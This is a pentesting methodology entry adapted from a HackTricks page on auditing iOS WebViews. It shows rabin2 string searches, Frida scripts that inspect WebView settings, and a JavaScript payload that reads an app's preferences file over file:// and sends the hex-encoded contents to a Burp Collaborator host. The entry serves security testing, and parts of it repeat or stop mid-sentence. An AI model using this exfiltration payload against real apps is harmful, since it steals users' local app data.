# iOS WebViews

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-5A6DB0B08C811DFD`
> Repository: shishirsub10/hacktricks
> Original path: mobile-pentesting/ios-pentesting/ios-webviews.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/mobile-pentesting/ios-pentesting/ios-webviews.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `xss`
**Platform:** Unknown
**Difficulty:** 

## Description

In Objective-C, the JSContext for a UIWebView can be retrieved with the following line of code:

## Concept

In the process of examining WebViews configurations, two primary types are focused on: UIWebView and WKWebView. For identifying these WebViews within a binary, commands are utilized, searching for specific class references and initialization methods. UIWebView Identification This command helps in locating instances of UIWebView by searching for text strings related to it in the binary. WKWebView Identification Similarly, for WKWebView, this command searches the binary for text strings indicative of its usage. Furthermore, to find how a WKWebView is initialized, the following command is executed, targeting the method signature related to its initialization:

## Objective

In Objective-C, the JSContext for a UIWebView can be retrieved with the following line of code:

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- WebViews types
- Static Analysis Overview
- Static Analysis Overview** (command 2)
- Static Analysis Overview** (command 3)

## Tools

strings, file, frida

## Phases

### analysis: WebViews types

WebViews are utilized within applications to display web content interactively. Various types of WebViews offer different functionalities and security features for iOS applications. Here's a brief overview: UIWebView, which is no longer recommended from iOS 12 onwards due to its lack of support for disabling JavaScript, making it susceptible to script injection and Cross-Site Scripting (XSS) attacks. WKWebView is the preferred option for incorporating web content into apps, offering enhanced con

```javascript
// Example of disabling JavaScript in WKWebView:
WKPreferences *preferences = [[WKPreferences alloc] init];
preferences.javaScriptEnabled = NO;
WKWebViewConfiguration *config = [[WKWebViewConfiguration alloc] init];
config.preferences = preferences;
WKWebView *webView = [[WKWebView alloc] initWithFrame:CGRectZero configuration:config];
```

### analysis: **Static Analysis Overview**

In the process of examining WebViews configurations, two primary types are focused on: UIWebView and WKWebView. For identifying these WebViews within a binary, commands are utilized, searching for specific class references and initialization methods. UIWebView Identification This command helps in locating instances of UIWebView by searching for text strings related to it in the binary. WKWebView Identification Similarly, for WKWebView, this command searches the binary for text strings indicative

```bash
rabin2 -zz ./WheresMyBrowser | egrep "UIWebView$"
```

### analysis: **Static Analysis Overview** (command 2)

In the process of examining WebViews configurations, two primary types are focused on: UIWebView and WKWebView. For identifying these WebViews within a binary, commands are utilized, searching for specific class references and initialization methods. UIWebView Identification This command helps in locating instances of UIWebView by searching for text strings related to it in the binary. WKWebView Identification Similarly, for WKWebView, this command searches the binary for text strings indicative

```bash
rabin2 -zz ./WheresMyBrowser | egrep "WKWebView$"
```

### analysis: **Static Analysis Overview** (command 3)

In the process of examining WebViews configurations, two primary types are focused on: UIWebView and WKWebView. For identifying these WebViews within a binary, commands are utilized, searching for specific class references and initialization methods. UIWebView Identification This command helps in locating instances of UIWebView by searching for text strings related to it in the binary. WKWebView Identification Similarly, for WKWebView, this command searches the binary for text strings indicative

```bash
rabin2 -zzq ./WheresMyBrowser | egrep "WKWebView.*frame"
```

### analysis: **JavaScript Configuration Verification**

For WKWebView, it's highlighted that disabling JavaScript is a best practice unless required. The compiled binary is searched to confirm that the javaScriptEnabled property is set to false, ensuring that JavaScript is disabled:

```bash
rabin2 -zz ./WheresMyBrowser | grep -i "javascriptenabled"
```

### analysis: **Only Secure Content Verification**

WKWebView offers the capability to identify mixed content issues, contrasting with UIWebView. This is checked using the hasOnlySecureContent property to ensure all page resources are loaded through secure connections. The search in the compiled binary is performed as follows:

```bash
rabin2 -zz ./WheresMyBrowser | grep -i "hasonlysecurecontent"
```

### analysis: **Dynamic Analysis Insights**

Dynamic analysis involves inspecting the heap for WebView instances and their properties. A script named webviews_inspector.js is used for this purpose, targeting UIWebView, WKWebView, and SFSafariViewController instances. It logs information about found instances, including URLs and settings related to JavaScript and secure content. Heap inspection can be conducted using ObjC.choose() to identify WebView instances and check javaScriptEnabled and hasonlysecurecontent properties. {% code title="w

```javascript
ObjC.choose(ObjC.classes['UIWebView'], {
  onMatch: function (ui) {
    console.log('onMatch: ', ui);
    console.log('URL: ', ui.request().toString());
  },
  onComplete: function () {
    console.log('done for UIWebView!');
  }
});

ObjC.choose(ObjC.classes['WKWebView'], {
  onMatch: function (wk) {
    console.log('onMatch: ', wk);
    console.log('URL: ', wk.URL().toString());
  },
  onComplete: function () {
    console.log('done for WKWebView!');
  }
});

ObjC.choose(ObjC.classes['SFSafariViewController'], {
  onMatch: function (sf) {
    console.log('onMatch: ', sf);
  },
  onComplete: function () {
    console.log('done for SFSafariViewController!');
  }
});

ObjC.choose(ObjC.classes['WKWebView'], {
  onMatch: function (wk) {
    console.log('onMatch: ', wk);
    console.log('javaScriptEnabled:', wk.configuration().preferences().javaScriptEnabled());
  }
});

ObjC.choose(ObjC.classes['WKWebView'], {
  onMatch: function (wk) {
    console.log('onMatch: ', wk);
    console.log('hasOnlySecureContent: ', wk.hasOnlySecureContent().toString());
  }
});
```

### analysis: **Dynamic Analysis Insights** (command 2)

Dynamic analysis involves inspecting the heap for WebView instances and their properties. A script named webviews_inspector.js is used for this purpose, targeting UIWebView, WKWebView, and SFSafariViewController instances. It logs information about found instances, including URLs and settings related to JavaScript and secure content. Heap inspection can be conducted using ObjC.choose() to identify WebView instances and check javaScriptEnabled and hasonlysecurecontent properties. {% code title="w

```bash
frida -U com.authenticationfailure.WheresMyBrowser -l webviews_inspector.js
```

### analysis: WebView Protocol Handling

Handling content in WebViews is a critical aspect, especially when dealing with various protocols such as http(s)://, file://, and tel://. These protocols enable the loading of both remote and local content within apps. It is emphasized that when loading local content, precautions must be taken to prevent users from influencing the file's name or path and from editing the content itself. WebViews offer different methods for content loading. For UIWebView, now deprecated, methods like loadHTMLStr

```bash
rabin2 -zz ./WheresMyBrowser | grep -i "loadHTMLString"
231 0x0002df6c 24 (4.__TEXT.__objc_methname) ascii loadHTMLString:baseURL:
```

### analysis: WebView Protocol Handling (command 2)

Handling content in WebViews is a critical aspect, especially when dealing with various protocols such as http(s)://, file://, and tel://. These protocols enable the loading of both remote and local content within apps. It is emphasized that when loading local content, precautions must be taken to prevent users from influencing the file's name or path and from editing the content itself. WebViews offer different methods for content loading. For UIWebView, now deprecated, methods like loadHTMLStr

```bash
ObjC.choose(ObjC.classes['WKWebView'], {
  onMatch: function (wk) {
    console.log('onMatch: ', wk);
    console.log('URL: ', wk.URL().toString());
    console.log('javaScriptEnabled: ', wk.configuration().preferences().javaScriptEnabled());
    console.log('allowFileAccessFromFileURLs: ',
            wk.configuration().preferences().valueForKey_('allowFileAccessFromFileURLs').toString());
    console.log('hasOnlySecureContent: ', wk.hasOnlySecureContent().toString());
    console.log('allowUniversalAccessFromFileURLs: ',
            wk.configuration().valueForKey_('allowUniversalAccessFromFileURLs').toString());
  },
  onComplete: function () {
    console.log('done for WKWebView!');
  }
});
```

### analysis: WebView Protocol Handling (command 3)

Handling content in WebViews is a critical aspect, especially when dealing with various protocols such as http(s)://, file://, and tel://. These protocols enable the loading of both remote and local content within apps. It is emphasized that when loading local content, precautions must be taken to prevent users from influencing the file's name or path and from editing the content itself. WebViews offer different methods for content loading. For UIWebView, now deprecated, methods like loadHTMLStr

```javascript
String.prototype.hexEncode = function(){
    var hex, i;
    var result = "";
    for (i=0; i<this.length; i++) {
        hex = this.charCodeAt(i).toString(16);
        result += ("000"+hex).slice(-4);
    }
    return result
}

var xhr = new XMLHttpRequest();
xhr.onreadystatechange = function() {
    if (xhr.readyState == XMLHttpRequest.DONE) {
        var xhr2 = new XMLHttpRequest();
        xhr2.open('GET', 'http://187e2gd0zxunzmb5vlowsz4j1a70vp.burpcollaborator.net/'+xhr.responseText.hexEncode(), true);
        xhr2.send(null);
    }
}
xhr.open('GET', 'file:///var/mobile/Containers/Data/Application/ED4E0AD8-F7F7-4078-93CC-C350465048A5/Library/Preferences/com.authenticationfailure.WheresMyBrowser.plist', true);
xhr.send(null);
```

### analysis: Accessing `JSContext` in Objective-C

In Objective-C, the JSContext for a UIWebView can be retrieved with the following line of code:

**Expected:** [webView valueForKeyPath:@"documentView.webView.mainFrame.javaScriptContext"]

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `mobile-pentesting/ios-pentesting/ios-webviews.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/mobile-pentesting/ios-pentesting/ios-webviews.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
